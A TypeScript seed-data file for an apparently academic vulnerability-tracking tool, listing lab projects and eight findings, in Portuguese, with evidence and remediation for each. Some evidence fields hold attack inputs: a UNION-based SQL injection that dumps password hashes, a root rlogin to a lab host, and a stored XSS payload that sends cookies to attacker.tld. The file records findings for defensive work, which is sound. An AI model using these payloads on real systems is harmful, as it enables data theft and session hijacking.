export interface ProjectRecord {
  id: string;
  name: string;
  type: string;
  target: string;
  environment: string;
  criticality: string;
  owner: string;
  description: string;
  createdAt: string;
  updatedAt?: string;
}

export interface FindingRecord {
  id: string;
  projectId: string;
  title: string;
  severity: string;
  status: string;
  assignee: string;
  discipline: string;
  owasp: string;
  cwe: string;
  cve: string;
  endpoint: string;
  description: string;
  impact: string;
  evidence: string;
  evidenceImage: string;
  remediation: string;
  createdAt: string;
  updatedAt: string;
}

export const SEVERITIES = [
  { id: "Crítica", label: "Crítica", weight: 10 },
  { id: "Alta", label: "Alta", weight: 7.5 },
  { id: "Média", label: "Média", weight: 5 },
  { id: "Baixa", label: "Baixa", weight: 2.5 },
  { id: "Informativa", label: "Informativa", weight: 1 },
] as const;

export const SEVERITY_IDS = [
  "Crítica",
  "Alta",
  "Média",
  "Baixa",
  "Informativa",
] as const;

export const CRITICALITIES = ["Crítica", "Alta", "Média", "Baixa"] as const;

export const STATUSES = [
  "Aberto",
  "Em Análise",
  "Em Correção",
  "Validando",
  "Corrigido",
  "Risco Aceito",
] as const;

export const DISCIPLINES = [
  "Segurança de Redes",
  "Segurança de Aplicações Web e Móveis",
  "Projeto e Desenvolvimento de Código Seguro",
] as const;

export const ASSET_TYPES = [
  "Aplicação Web",
  "API / Microserviço",
  "Aplicativo Mobile",
  "Infraestrutura / Rede",
  "Repositório de Código",
] as const;

export const ENVIRONMENTS = [
  "Produção",
  "Homologação",
  "Desenvolvimento",
  "Laboratório",
] as const;

export const OWASP_TOP_10 = [
  "A01:2021 - Broken Access Control",
  "A02:2021 - Cryptographic Failures",
  "A03:2021 - Injection",
  "A04:2021 - Insecure Design",
  "A05:2021 - Security Misconfiguration",
  "A06:2021 - Vulnerable and Outdated Components",
  "A07:2021 - Identification and Authentication Failures",
  "A08:2021 - Software and Data Integrity Failures",
  "A09:2021 - Security Logging and Monitoring Failures",
  "A10:2021 - Server-Side Request Forgery (SSRF)",
  "M1:2024 - Improper Credential Usage (Mobile)",
  "M9:2024 - Insecure Data Storage (Mobile)",
  "Rede/Infra - Exposição de Serviço",
] as const;

export const COMMON_CWES = [
  "CWE-89 - SQL Injection",
  "CWE-79 - Cross-Site Scripting (XSS)",
  "CWE-352 - Cross-Site Request Forgery (CSRF)",
  "CWE-639 - Authorization Bypass Through User-Controlled Key (IDOR)",
  "CWE-798 - Use of Hard-coded Credentials",
  "CWE-287 - Improper Authentication",
  "CWE-306 - Missing Authentication for Critical Function",
  "CWE-532 - Insertion of Sensitive Information into Log File",
  "CWE-312 - Cleartext Storage of Sensitive Information",
  "CWE-200 - Exposure of Sensitive Information",
  "CWE-918 - Server-Side Request Forgery (SSRF)",
  "CWE-16 - Security Misconfiguration",
  "CWE-78 - OS Command Injection",
  "CWE-522 - Insufficiently Protected Credentials",
] as const;

export const TEAM_MEMBERS = [
  "Luiz Gabriel",
  "Ronald Vieira",
  "Pedro",
  "Paulo",
  "Abel",
] as const;

export const SEED_PROJECTS: ProjectRecord[] = [
  {
    id: "proj-portal-web",
    name: "Portal Acadêmico Web",
    type: "Aplicação Web",
    target: "https://portal-academico.lab.icomp.ufam.edu.br",
    environment: "Homologação",
    criticality: "Alta",
    owner: "Luiz Gabriel",
    description:
      "Sistema web de gestão de matrículas, notas e documentos acadêmicos com API REST em Node.js e frontend SPA.",
    createdAt: "2026-11-28T14:00:00.000Z",
  },
  {
    id: "proj-mobile-campus",
    name: "App Mobile CampusPass",
    type: "Aplicativo Mobile",
    target: "br.edu.ufam.campuspass (Android / iOS v2.4)",
    environment: "Produção",
    criticality: "Alta",
    owner: "Paulo",
    description:
      "Aplicativo móvel de carteirinha estudantil digital, acesso ao RU e notificações institucionais.",
    createdAt: "2026-11-30T10:30:00.000Z",
  },
  {
    id: "proj-infra-dmz",
    name: "Infraestrutura Lab Redes (DMZ)",
    type: "Infraestrutura / Rede",
    target: "10.0.0.0/24 (Host alvo: 10.0.0.3)",
    environment: "Laboratório",
    criticality: "Crítica",
    owner: "Ronald Vieira",
    description:
      "Segmento de rede de testes contendo servidores de aplicação, banco de dados e serviços legados avaliados em varredura.",
    createdAt: "2026-12-01T09:15:00.000Z",
  },
];

export const SEED_FINDINGS: FindingRecord[] = [
  {
    id: "VULN-001",
    projectId: "proj-portal-web",
    title: "SQL Injection na busca de disciplinas (/api/courses)",
    severity: "Crítica",
    status: "Em Correção",
    assignee: "Luiz Gabriel",
    discipline: "Segurança de Aplicações Web e Móveis",
    owasp: "A03:2021 - Injection",
    cwe: "CWE-89 - SQL Injection",
    cve: "",
    endpoint: "GET /api/courses?q=",
    description:
      'O parâmetro de query "q" é concatenado diretamente na consulta SQL sem parametrização, permitindo extração arbitrária de dados do banco PostgreSQL.',
    impact:
      "Exposição de registros de alunos, hashes de senha e possível escalação de privilégios no banco de dados.",
    evidence:
      "Request:\nGET /api/courses?q=' UNION SELECT username, password_hash, email FROM users-- HTTP/1.1\nHost: portal-academico.lab.icomp.ufam.edu.br\n\nResponse: 200 OK (retornou 482 registros da tabela users)",
    evidenceImage: "",
    remediation:
      'Substituir a concatenação de strings por consultas parametrizadas (prepared statements) ou ORM com bind parameters.\n\nExemplo seguro (Prisma / pg):\nconst res = await db.query("SELECT id, name FROM courses WHERE name ILIKE $1", [`%${q}%`]);',
    createdAt: "2026-12-02T11:20:00.000Z",
    updatedAt: "2026-12-07T15:10:00.000Z",
  },
  {
    id: "VULN-002",
    projectId: "proj-infra-dmz",
    title: "Serviço RSH exposto na porta 512/tcp permitindo RCE como root",
    severity: "Crítica",
    status: "Aberto",
    assignee: "Ronald Vieira",
    discipline: "Segurança de Redes",
    owasp: "Rede/Infra - Exposição de Serviço",
    cwe: "CWE-306 - Missing Authentication for Critical Function",
    cve: "CVE-1999-0651",
    endpoint: "10.0.0.3:512/tcp (exec / rsh)",
    description:
      "Varredura Nmap identificou o serviço legado rsh/rexec ativo na porta 512/tcp com relação de confiança permissiva (+ + em .rhosts), permitindo execução remota de comandos sem autenticação forte.",
    impact:
      "Comprometimento total do servidor (shell root) a partir de qualquer host na sub-rede 10.0.0.0/24.",
    evidence:
      "nmap -sV -p 512 10.0.0.3\nPORT    STATE SERVICE VERSION\n512/tcp open  exec    netkit-rsh rexecd\n\nTeste controlado: rlogin -l root 10.0.0.3 -> uid=0(root) gid=0(root)",
    evidenceImage: "",
    remediation:
      "Desativar completamente os serviços rsh/rlogin/rexec no inetd/systemd, remover arquivos .rhosts, bloquear as portas 512-514/tcp no firewall/ACL e migrar administração remota exclusivamente para SSH com autenticação por chave pública.",
    createdAt: "2026-12-02T14:40:00.000Z",
    updatedAt: "2026-12-02T14:40:00.000Z",
  },
  {
    id: "VULN-003",
    projectId: "proj-portal-web",
    title: "IDOR no download de histórico escolar (/api/students/:id/transcript)",
    severity: "Alta",
    status: "Em Análise",
    assignee: "Pedro",
    discipline: "Projeto e Desenvolvimento de Código Seguro",
    owasp: "A01:2021 - Broken Access Control",
    cwe: "CWE-639 - Authorization Bypass Through User-Controlled Key (IDOR)",
    cve: "",
    endpoint: "GET /api/students/{id}/transcript",
    description:
      "A rota valida apenas se o usuário possui um JWT válido, mas não verifica se o :id requisitado pertence ao usuário autenticado ou se o perfil tem permissão administrativa.",
    impact:
      "Qualquer aluno autenticado pode baixar o histórico escolar e dados pessoais (CPF, notas) de outros estudantes alterando o ID numérico na URL.",
    evidence:
      "Usuário autenticado: matrícula 22401905\nRequisição: GET /api/students/22401800/transcript\nAuthorization: Bearer eyJhbGciOiJIUzI1NiJ9...\nRetorno: 200 OK (application/pdf - Histórico de terceiro)",
    evidenceImage: "",
    remediation:
      'Implementar verificação de ownership no middleware/controller: comparar req.user.id === req.params.id (ou validar role === "ADMIN"). Preferir UUIDs não sequenciais e aplicar princípio do menor privilégio.',
    createdAt: "2026-12-03T09:15:00.000Z",
    updatedAt: "2026-12-05T10:00:00.000Z",
  },
  {
    id: "VULN-004",
    projectId: "proj-mobile-campus",
    title: "Armazenamento inseguro de token JWT e senha em SharedPreferences",
    severity: "Alta",
    status: "Validando",
    assignee: "Paulo",
    discipline: "Segurança de Aplicações Web e Móveis",
    owasp: "M9:2024 - Insecure Data Storage (Mobile)",
    cwe: "CWE-312 - Cleartext Storage of Sensitive Information",
    cve: "",
    endpoint: "/data/data/br.edu.ufam.campuspass/shared_prefs/auth.xml",
    description:
      "O aplicativo Android persiste o token de sessão e credenciais em texto puro dentro de SharedPreferences sem criptografia de hardware.",
    impact:
      "Em dispositivos com root, backups ADB não protegidos ou acesso físico, atacantes podem extrair o token e sequestrar a conta do estudante.",
    evidence:
      '<map>\n  <string name="jwt_token">eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...</string>\n  <string name="user_pwd">Senha@2026</string>\n</map>',
    evidenceImage: "",
    remediation:
      'Remover completamente o armazenamento de senha local e migrar o armazenamento de tokens para EncryptedSharedPreferences respaldado pelo Android Keystore (e Keychain no iOS), além de definir android:allowBackup="false".',
    createdAt: "2026-12-03T16:05:00.000Z",
    updatedAt: "2026-12-08T11:30:00.000Z",
  },
  {
    id: "VULN-005",
    projectId: "proj-portal-web",
    title: "Stored XSS no campo de observações do fórum de avisos",
    severity: "Alta",
    status: "Corrigido",
    assignee: "Abel",
    discipline: "Segurança de Aplicações Web e Móveis",
    owasp: "A03:2021 - Injection",
    cwe: "CWE-79 - Cross-Site Scripting (XSS)",
    cve: "",
    endpoint: "POST /api/announcements",
    description:
      "O conteúdo HTML enviado no corpo de avisos era renderizado com innerHTML sem sanitização, permitindo execução de JavaScript arbitrário no navegador de todos os usuários que visualizam o aviso.",
    impact:
      "Roubo de cookies/tokens de sessão, redirecionamento malicioso e execução de ações em nome de professores e alunos.",
    evidence:
      "Payload persistido: <img src=x onerror=\"fetch('https://attacker.tld/?c='+document.cookie)\">\nExecutado ao abrir /announcements/42.",
    evidenceImage: "",
    remediation:
      "Renderizar texto com textContent ou sanitizar HTML com DOMPurify, configurar Content-Security-Policy (CSP) restritivo e marcar cookies de sessão com flags HttpOnly, Secure e SameSite=Strict.",
    createdAt: "2026-12-04T08:50:00.000Z",
    updatedAt: "2026-12-08T17:45:00.000Z",
  },
  {
    id: "VULN-006",
    projectId: "proj-mobile-campus",
    title: "Chave de API hardcoded e logging de dados sensíveis no código-fonte",
    severity: "Média",
    status: "Aberto",
    assignee: "Paulo",
    discipline: "Projeto e Desenvolvimento de Código Seguro",
    owasp: "A09:2021 - Security Logging and Monitoring Failures",
    cwe: "CWE-798 - Use of Hard-coded Credentials",
    cve: "",
    endpoint: "src/services/apiClient.ts:14",
    description:
      "Durante revisão de código seguro, foi identificada uma chave de API fixa no repositório Git e chamadas console.log imprimindo CPF e headers Authorization no Logcat.",
    impact:
      "Abuso da API por terceiros que façam engenharia reversa do APK e vazamento de dados pessoais (LGPD) em logs do dispositivo.",
    evidence:
      'const API_SECRET = "ufam_live_98a7sd98a7sd987";\nconsole.log("Auth header:", headers.Authorization, "CPF:", user.cpf);',
    evidenceImage: "",
    remediation:
      "Revogar imediatamente a chave exposta, mover segredos para variáveis de ambiente no backend proxy, configurar pre-commit secret scanning (gitleaks) e remover/mascarar PII de todos os logs em produção.",
    createdAt: "2026-12-05T13:10:00.000Z",
    updatedAt: "2026-12-05T13:10:00.000Z",
  },
  {
    id: "VULN-007",
    projectId: "proj-infra-dmz",
    title: "Ausência de cabeçalhos de segurança HTTP no proxy reverso Nginx",
    severity: "Média",
    status: "Em Correção",
    assignee: "Ronald Vieira",
    discipline: "Segurança de Redes",
    owasp: "A05:2021 - Security Misconfiguration",
    cwe: "CWE-16 - Security Misconfiguration",
    cve: "",
    endpoint: "https://portal-academico.lab.icomp.ufam.edu.br (Nginx 1.24)",
    description:
      "As respostas HTTP não incluem Strict-Transport-Security (HSTS), Content-Security-Policy (CSP), X-Frame-Options nem X-Content-Type-Options, e o header Server expõe a versão exata do Nginx.",
    impact:
      "Aumenta superfície para clickjacking, MIME sniffing, downgrade de HTTPS e fingerprinting do servidor.",
    evidence:
      "curl -I https://portal-academico.lab.icomp.ufam.edu.br\nHTTP/2 200\nserver: nginx/1.24.0 (Ubuntu)\n(Sem HSTS, CSP, X-Frame-Options)",
    evidenceImage: "",
    remediation:
      'Adicionar diretivas no bloco server do Nginx:\nserver_tokens off;\nadd_header Strict-Transport-Security "max-age=31536000; includeSubDomains" always;\nadd_header X-Frame-Options "DENY" always;\nadd_header X-Content-Type-Options "nosniff" always;',
    createdAt: "2026-12-06T10:00:00.000Z",
    updatedAt: "2026-12-07T09:20:00.000Z",
  },
  {
    id: "VULN-008",
    projectId: "proj-portal-web",
    title: "Política de senha fraca sem bloqueio contra força bruta no /login",
    severity: "Baixa",
    status: "Corrigido",
    assignee: "Luiz Gabriel",
    discipline: "Projeto e Desenvolvimento de Código Seguro",
    owasp: "A07:2021 - Identification and Authentication Failures",
    cwe: "CWE-287 - Improper Authentication",
    cve: "",
    endpoint: "POST /api/auth/login",
    description:
      "O endpoint de autenticação permitia senhas de 4 caracteres e não possuía rate limiting por IP/conta.",
    impact:
      "Facilita ataques automatizados de credential stuffing e força bruta em contas de usuários.",
    evidence:
      "Teste com 200 requisições/minuto em POST /api/auth/login retornou 401 sem bloqueio ou HTTP 429.",
    evidenceImage: "",
    remediation:
      "Aplicar rate limiting (ex.: máx. 5 tentativas/minuto com backoff exponencial), exigir mínimo de 10 caracteres com hash Argon2id/bcrypt e registrar alertas de tentativas falhas.",
    createdAt: "2026-12-06T16:40:00.000Z",
    updatedAt: "2026-12-09T11:00:00.000Z",
  },
];
